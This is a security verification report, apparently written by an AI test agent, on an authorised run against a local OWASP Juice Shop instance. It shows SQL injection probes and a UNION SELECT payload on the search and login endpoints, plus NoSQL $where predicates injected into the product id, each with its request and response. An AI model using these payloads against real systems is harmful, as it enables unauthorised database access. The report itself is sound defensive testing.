# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 14:52 UTC · AppSec Verifier 0.1.0a1 (9ae5476e, 2026-12-21) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 14:52 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 10/10 scheduled findings started (100%) · 11/13 runs including variants
- **Undecided** 2 no progress · 2 insufficient evidence (by attempt)
- **Test agent** 77 model calls · 692.12s · $2.4011 at API prices
- **Technical QA** 5 model calls · 88.75s · $0.4547 at API prices
- **Presentation** 15 model calls · 169.39s · $1.0555 at API prices
- **Evidence QA** 9 model calls · 63.55s · $0.6739 at API prices

## Summary

🟥 **7 verified** · 🟨 3 undecided · 10 of 110 findings selected

**Confirmed by assessment severity** 3 critical · 4 high

**Findings requiring review (2)**

- [T-062](#t-062) · Technical QA needs attention
- [T-081](#t-081) · Technical QA needs attention

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 2 | 0 | 0 | 0 | 0 |
| NoSQL injection | 4 | 4 | 1 | 0 | 3 | 0 | 0 |
| Code injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### SQL injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-007](#t-007) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-006](#t-006) · SQL injection in login authentication query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 1 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-033](#t-033) · NoSQL $where injection in product review lookup and order tracking | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟨 Undecided | [T-034](#t-034) · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18 | 🟠 High | No proof: the test ran, but the selected text is part of a sent value, so its presence may be an echo. |
| 🟨 Undecided · Technical QA needs attention | [T-062](#t-062) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | No proof: the agent's confirmation failed the proof check: the selected text is part of a sent value, so its presence may be an echo. |
| 🟨 Undecided · Technical QA needs attention | [T-081](#t-081) · NoSQL operator injection — routes/likeProductReviews.ts:25 | 🟡 Medium | Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |

### Code injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-008](#t-008) · Server-side eval of user profile username — routes/userProfile.ts:65 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |
| 🟥 **Verified** | [T-050](#t-050) · Stored username evaluated with eval in profile page — routes/userProfile.ts:65 | **🟠 High → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |
| 🟥 **Verified** | [T-049](#t-049) · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23 | **🟠 High → 🔴 Critical** | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### Template injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-033](#t-033) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-050](#t-050) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-049](#t-049) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

## Tested findings

### SQL injection

<a id="t-007"></a>
#### 🟥 T-007 · SQL injection in product search query — routes/search.ts:23

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 2 of 2 variants tested. Result based on variant variant-002. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-007)

##### 🟨 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 14:53 UTC | [F-007](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-007) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| 6 | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| 7 | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| 8 | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| 9 | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| 10 | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 11 | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| 12 | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| 13 | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| 14 | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| 15 | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| 16 | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 19 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 20 | `GET /rest/products/search?q=%27+UNION+SELECT+NULL%2C%271bfe7de21b7b%27%7C%7C%27c0a299d889…` | anonymous | 500, 982 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 20, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 982 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 20, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-007-22b38d0181804489-poc.har`

##### 🟥 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 14:54 UTC | [F-007](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-007) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 5, 11: no engine error; balanced '"', steps 7, 13: no engine error; balanced '`', steps 9, 15: no engine error; syntax break "'", steps 4, 10: engine error; syntax break '"', steps 6, 12: no engine error; syntax break '`', steps 8, 14: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **5** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **11** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 18 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 19 | `GET /rest/products/search?q=%27%29%29++UNION+SELECT+NULL%2C%279d3f7da00f6a%27%7C%7C%27a77…` | anonymous | 500, 1078 bytes |
| 22 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| … | 9 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-1.png](evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-2.png](evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-007-ceaec333adb60704-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 7, 8, 9, 12, 13, 14, 15.

```text
Test agent's account: Sending q=apple' to the unauthenticated product search endpoint breaks the backend SQL statement (HTTP 500, engine error), while the balanced control q=apple'' (which closes the quote validly) returns normally (HTTP 200). This asymmetry, reproduced twice, shows the q value is concatenated unescaped into a raw SQL query, confirming the injection described in the finding.
```

**Attack · step 4** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Unauthenticated request with a single quote in q triggers a backend SQL engine error (HTTP 500).
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Balanced double-quote variant (apple'') closes the string validly and returns normally (HTTP 200).
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Normal request · step 6** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Double-quote character alone does not break the query (HTTP 200), showing the break is specific to the single quote use…
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 10** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat of the single-quote break control: again HTTP 500 engine error.
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 11** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of the balanced single-quote control: again HTTP 200, confirming the stable true/false split.
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 9** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 13** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 15** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 8** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 12** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 14** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 24 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 1078 B · 500, 2021 B

the agent said: "The q parameter is concatenated unescaped into a raw SQL LIKE query; a UNION SELECT payload closing the string/parens can append arbitrary SELECT output to the JSON product list, proving SQL injection via a returned marker."

experiment check: the controls stopped at step 39, where control 'true #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-007-ceaec333adb60704-exchanges.json`, `evidence/T-007-ceaec333adb60704-poc.har`, `evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-1.png`, `evidence/T-007-ceaec333adb60704-sql-injection-in-product-search-query-http-2.png`

<a id="t-006"></a>
#### 🟥 T-006 · SQL injection in login authentication query — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-006)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 14:55 UTC | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png)

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-9195e456f4b3ceee-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 4. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 11, 12, 13, 14.

```text
Test agent's account: Sending an email value ending in a single quote to POST /rest/user/login breaks the backend SQL query (500 engine error), while the same value with the quote balanced is treated as ordinary input (401 Invalid credentials). This confirms the raw SQL string is built by unsafe interpolation of the email field, the root cause described in T-006.
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced quote in email field
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpassword_vrff5e58683","email":"nonexistent_vrff5e58683@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced quote counterpart in email field
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpassword_vrff5e58683","email":"nonexistent_vrff5e58683@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of unbalanced quote attempt
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpassword_vrff5e58683","email":"nonexistent_vrff5e58683@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of balanced quote counterpart
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpassword_vrff5e58683","email":"nonexistent_vrff5e58683@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 5** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 7** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpassword_vrff5e58683","email":"⟦nonexistent_vrff5e58683@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-006-9195e456f4b3ceee-exchanges.json`, `evidence/T-006-9195e456f4b3ceee-poc.har`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-033"></a>
#### 🟥 T-033 · NoSQL $where injection in product review lookup and order tracking

**Verified** · confidence medium · **🟠 High → 🔴 Critical**

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-033)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-21 14:56 UTC | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 8, 13: text present; true condition, steps 9, 11, 14, 16: text present; false condition, steps 10, 12, 15, 17: text absent. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 5 | `GET /rest/products/1%27%20%26%26%20%28824777%3D%3D%3D824777%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 500, 2552 bytes |
| **8** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **9** | `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D569388%29/reviews` | anonymous | 200, 395 bytes |
| **10** | `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D577177%29/reviews` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D569388%29/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D577177%29/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D569388%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D577177%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D569388%29/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D577177%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png)

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-2daf02f0b4f0df7b-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 13, 14, 15, 16.

```text
Test agent's account: An unauthenticated GET to /rest/products/:id/reviews lets an attacker inject a JavaScript boolean predicate into the server-side $where clause via the id path parameter. True predicates return the full review set; false predicates return an empty set, proving the predicate is evaluated by the database engine rather than treated as a literal id.
```

**Normal request · step 8** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with id=1 returns the normal review list
Verifier's observation: text present: ""product""
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw","liked":true},
```

**Attack · step 9** · `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D569388%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: id injected with a true JS predicate (569388===569388) still returns the same list
Verifier's observation: text present: ""product""
⟦GET /rest/products/1 && (569388===569388)/reviews⟧: injected boolean predicate in id parameter
```

```http
⟦GET /rest/products/1 && (569388===569388)/reviews⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw","liked":true},
```

